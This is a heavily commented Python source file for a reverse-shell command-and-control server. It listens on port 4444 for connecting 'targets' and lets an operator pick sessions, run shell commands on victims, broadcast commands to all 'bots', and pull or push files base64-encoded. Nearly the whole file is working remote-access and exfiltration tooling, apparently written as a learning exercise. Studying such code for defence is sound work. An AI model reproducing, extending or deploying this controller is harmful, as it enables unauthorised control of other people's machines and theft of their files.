#Imports the socket module to create and manage network connections.
import socket
# Imports the json module to encode and decode JSON data.
import json
# Imports the base64 module to encode and decode data in base64 format, used for file transfer.
import base64
import threading

# Defines the sendtoall function to send data to all connected targets.
def sendtoall(target, data):
    # Converts the data to a JSON string.
    json_data = json.dumps(data)
    # Iterates over all connected targets.
    for target in targets:
        # Sends the encrypted data to the target, encoded in UTF-8.
        target.send(json_data.encode("utf-8"))


def run(target, ip):
    # Defines a function to send data to the connected target.
    def send(data):
        # Converts the data to a JSON string.
        json_data = json.dumps(data)
        #  Sends the JSON-encoded data to the target.
        target.send(json_data.encode("utf-8"))

    # Defines a function to receive data from the connected target.
    def receive():
        # Initializes an empty string to store incoming data.
        json_data = ""
        # Starts an infinite loop to continuously receive data.
        while True:
            # Attempts to receive and decode the data.
            try:
                # Receives data from the target in chunks of 1024 bytes and decodes it.
                json_data += target.recv(1024).decode("utf-8")
                # Attempts to decode the JSON string into a Python object and return it.
                return json.loads(json_data)
            # Catches value errors (e.g., incomplete JSON data) and continues to receive more data.
            except ValueError:
                continue

    # Starts an infinite loop to keep receiving commands.
    while True:
        # Prompts the user to enter a command.
        command = input("Shell# :")
        # Sends the command to the target.
        send(command)
        # Checks if the command is 'exit'.
        if command == "exit":
            # Exits the loop, terminating the function.
            break
        # Checks if the command is 'cd' to change the directory.
        elif command[:2] == "cd" and len(command) > 1:
            # Continues to the next iteration without any additional action.
            continue
        # Checks if the command is 'download'.
        elif command[:8] == "download":
            # Opens the specified file in write-binary mode.
            with open(command[9:], "wb") as f:
                # Receives the file data from the target.
                file_data = receive()
                # Decodes the base64-encoded data and writes it to the file.
                f.write(base64.b64decode(file_data))
        elif command[:6] == "upload":
            # Opens the specified file in read-binary mode.
            with open(command[7:], "rb") as f:
                # Reads the file, encodes it in base64, and sends it to the target.
                send(base64.b64encode(f.read()))
        # Executes any other command.
        else:
            # Receives the result of the command execution from the target and encodes it to UTF-8.
            result = receive().encode("utf-8")
            # Decodes the result from UTF-8 and prints it.
            print(result.decode("utf-8"))

def server():
    global clients

    while True:
        if stop_server:
            break
        sock.settimeout(1)
        try:
            target, ip = sock.accept()
            targets.append(target)
            ips.append(ip)
            print(str(targets[clients]) + "-----" + str(ips[clients]) + " Has connected")
            clients += 1
        except:
            pass



global sock
ips = []
targets = []
# Creates a TCP socket.
sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
# Sets the socket option to reuse the address. reuse this port even if the OS thinks it's still busy due to previous connections. 1 is enabled, 0 disabled
sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
# Binds the socket to the specified IP address and port.
sock.bind(("192.168.0.36", 4444))
# Listens for incoming connections with a backlog of 0, meaning the server can accept one connection at a time.
sock.listen()

clients = 0

stop_server = False

print("[+] Waiting for targets to connect.....")

thread = threading.Thread(target=server)
thread.start()

while True:
    command = input("*Center: ")
    if command == "targets":
        count = 0
        for ip in ips:
            print("Session " + str(count) + "-------" + str(ip))
            count += 1
    elif command[:7] == "session":
        try:
            num = int(command[8:])
            tarnum = targets[num]
            tarip = ips[num]
            run(tarnum, tarip)
        except:
            print("[!!!] No session under this number!")
    elif command == "quit":
        for target in targets:
            target.close()
        sock.close()
        stop_server = True
        thread.join()
        break
    elif command[:7] == "sendall":
        try:
            sendtoall(targets,command)
        except:
            print("[!!!] Could not send command to all bots.")
    else:
        print("[!!!!!] Command not exist")